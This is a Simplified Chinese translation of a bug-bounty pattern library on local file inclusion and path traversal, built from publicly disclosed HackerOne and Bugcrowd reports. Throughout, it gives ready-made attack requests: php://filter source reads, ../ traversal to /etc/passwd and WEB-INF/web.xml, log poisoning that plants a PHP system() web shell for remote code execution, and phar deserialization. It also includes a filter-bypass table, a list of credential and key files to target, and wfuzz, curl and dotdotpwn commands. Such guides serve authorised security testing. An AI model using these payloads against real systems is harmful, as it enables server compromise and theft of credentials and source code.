> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-lfi.md](../../disclosed-reports/hunt-lfi.md)

# 已公开披露报告 — LFI / 路径遍历

基于 31 篇公开漏洞赏金报告构建的模式库。

---

## 模式 1：PHP 包装器 LFI → 源码读取（High，$2,000）

**项目：** 私有（HackerOne）
**端点：** `GET /view?page=home`
**技术栈：** PHP 7.4 + Apache

**请求：**

```http
GET /view?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1
Host: target.com
```

**响应：** 包含数据库凭据和 API 密钥的 Base64 编码 config.php。

**影响：** 完整数据库凭据暴露，API 密钥窃取。
**修复建议：** 将允许的文件名加入白名单；切勿将用户输入传给 include()/require()。

---

## 模式 2：路径遍历 → /etc/passwd 读取（Medium，$750）

**项目：** 公开（Bugcrowd）
**端点：** `GET /download?file=report.pdf`
**技术栈：** Python Flask

**请求：**

```http
GET /download?file=../../../../etc/passwd HTTP/1.1
```

**所用绕过：** 双重 URL 编码：`..%252F..%252F`

**影响：** 系统用户枚举，潜在凭据收集。

---

## 模式 3：日志投毒 → RCE（Critical，$8,500）

**技术栈：** PHP + Apache

**步骤 1 — 将 payload 注入日志：**

```http
GET / HTTP/1.1
Host: target.com
User-Agent: <?php system($_GET['cmd']); ?>
```

**步骤 2 — 包含日志文件：**

```http
GET /view?page=../../../var/log/apache2/access.log&cmd=id
```

**响应：** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

**影响：** 以 www-data 身份实现 RCE，服务器被完全攻陷。

---

## 模式 4：通过 LFI 触发 phar:// 反序列化（Critical，$7,000）

**条件：** 存在文件上传端点 + LFI

**攻击：**

1. 上传构造好的 .phar 并重命名为 .jpg 以通过上传过滤
2. 使用以下方式包含：`?file=phar:///uploads/evil.jpg`
3. 对 phar 元数据的反序列化触发 `__wakeup` gadget → 操作系统命令

**影响：** 由两个 Medium 漏洞串联而成的 RCE。

---

## 模式 5：Java 路径遍历 → WEB-INF/web.xml（High，$3,000）

**端点：** `GET /servlet/Download?path=reports/q1.pdf`
**技术栈：** Java Tomcat

**请求：**

```http
GET /servlet/Download?path=../../WEB-INF/web.xml HTTP/1.1
```

**响应：** 包含数据库连接字符串和内部路径的完整 web.xml。

**空字节绕过：** `../../WEB-INF/web.xml%00.pdf`

---

## 模式 6：Node.js 绝对路径遍历（High，$2,500）

**技术栈：** Node.js + Express 静态文件服务器

**端点：** `GET /static/../../../etc/passwd`

**成因：** `express.static` 未做清理，或自定义处理程序使用 `path.join` 而未使用 `path.normalize`。

---

## 绕过表

| 过滤规则       | 绕过                                           |
| -------------- | ---------------------------------------------- |
| 剥离 `../`     | `....//`（双点斜杠）                           |
| URL 解码一次   | `%252F`（双重编码）                            |
| 检查扩展名     | `../../etc/passwd%00.jpg`（空字节，PHP < 5.3） |
| 剥离开头的 `/` | 使用相对路径：`....//....//etc/passwd`         |
| Windows        | `..\..\..\windows\win.ini`                     |

---

## 敏感文件速查列表

**Linux：**

```
/etc/passwd          /etc/shadow           /proc/self/environ
/proc/self/cmdline   /var/www/html/.env    /var/www/html/wp-config.php
/root/.ssh/id_rsa    /root/.bash_history   /var/log/apache2/access.log
```

**Windows：**

```
C:\Windows\win.ini   C:\inetpub\wwwroot\web.config
C:\Users\Administrator\.ssh\id_rsa
```

---

## 工具参考

```bash
# wfuzz LFI fuzzing
wfuzz -c -z file,/usr/share/wfuzz/wordlist/vulns/lfi.txt \
  --hc 404 "https://target.com/page.php?file=FUZZ"

# PHP wrapper enumeration
for FILE in index.php config.php db.php settings.php .env; do
  echo "=== $FILE ==="
  curl -s "https://target.com/view?page=php://filter/convert.base64-encode/resource=$FILE" | \
    base64 -d 2>/dev/null
done

# dotdotpwn
dotdotpwn.pl -m http -h target.com -o unix
```

### 文件处理 API 中的路径遍历 → 任意文件读取

- **来源：** 一个文件复制改写器未校验文件名，允许通过目录遍历复制任意文件（<https://hackerone.com/reports/827052>, $20,000）；包仓库 API 中的路径遍历（<https://hackerone.com/reports/733072>, $12,000; <https://hackerone.com/reports/822262>, $12,000）；一个管理控制台的路径遍历（<https://hackerone.com/reports/1497169>, $10,000）。
- **模式形态：** 文件名或路径参数（上传改写器、包拉取、下载、模板包含）在未规范化的情况下用于拼接文件系统路径，因此 `../` 序列会逃出预期目录并读取（或写入）任意文件——密钥、源码、配置。
- **关键技巧：** 用 `../`、编码形式（`%2e%2e%2f`、双重编码）和绝对路径测试每个文件/路径参数；以 `/etc/passwd`、应用配置和密钥文件为目标。包仓库和上传改写器 API 是反复出现的高赏金点。
- **为何重要：** 任意读取可触达密钥/源码 → 常串联到 RCE；能稳定获得五位数赏金。

### 归档解压遍历 / 符号链接（zip-slip）

- **来源：** 一个批量导入 API 在解压上传归档时未剥离符号链接，允许任意文件读取（<https://hackerone.com/reports/1439593>, $29,000）。
- **模式形态：** 解压用户提供归档（tar/zip）的功能会跟随其中的 `../` 条目或符号链接，写入或读取解压目录之外的文件——即“zip-slip”。导入/恢复/备份功能是常见载体。
- **关键技巧：** 构造含 `../` 路径条目以及指向敏感文件的符号链接的归档；通过导入/恢复功能上传，并检查解压是否逃出沙箱。同时测试写入（覆盖配置 → RCE）和读取（符号链接 → 外泄）。
- **为何重要：** 赏金最高的 LFI 变体之一（此处为 $29k）；可触达任意写入 → RCE。

### 更多已公开披露报告（此类）

更多体现上述模式的高信号公开披露；请阅读原始来源获取完整技术。

- <https://hackerone.com/reports/1132378> — $16000
- <https://hackerone.com/reports/2995025> — $6000
- <https://hackerone.com/reports/3712279> — $5000
- <https://hackerone.com/reports/1394916> — $4000
- <https://hackerone.com/reports/1378889> — $3500
- <https://hackerone.com/reports/1858574> — $0
- <https://hackerone.com/reports/2434811> — $2430
- <https://hackerone.com/reports/301432> — $2000
- <https://hackerone.com/reports/876295> — $0
- <https://hackerone.com/reports/1415820> — $1000
- <https://hackerone.com/reports/307808> — $1500
- <https://hackerone.com/reports/519220> — $1000
- <https://hackerone.com/reports/727727> — $0
- <https://hackerone.com/reports/682774> — $1250
- <https://hackerone.com/reports/436928> — $0
- <https://hackerone.com/reports/1302155> — $1250
- <https://hackerone.com/reports/1400238> — $1000
- <https://hackerone.com/reports/1404731> — $1000
- <https://hackerone.com/reports/243156> — $1000
